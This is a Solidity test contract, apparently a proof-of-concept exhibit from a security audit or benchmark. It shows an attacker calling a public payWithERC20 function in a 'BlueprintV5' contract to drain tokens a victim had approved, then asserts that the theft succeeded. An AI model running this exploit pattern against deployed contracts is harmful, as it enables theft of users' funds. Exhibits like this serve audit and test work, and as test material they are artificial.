// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_260_L04_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Admin enables mockToken as payment token and sets create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim receives tokens and approves BlueprintV5 for more than needed
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);

        // Attacker drains victim's approved tokens via public payWithERC20
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 1000e18, VICTIM, ATTACKER);

        // Victim's legitimate createAgentWithToken call now fails (allowance consumed)
        vm.prank(VICTIM);
        address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                bytes32(uint256(1)), "proposal", address(0), "url", address(mockToken)
            )
        );

        // Assert harmful outcome: attacker gained victim's tokens
        assertEq(mockToken.balanceOf(ATTACKER), 1000e18, "attacker did not drain victim");
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim still has tokens");

        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);
    }
}
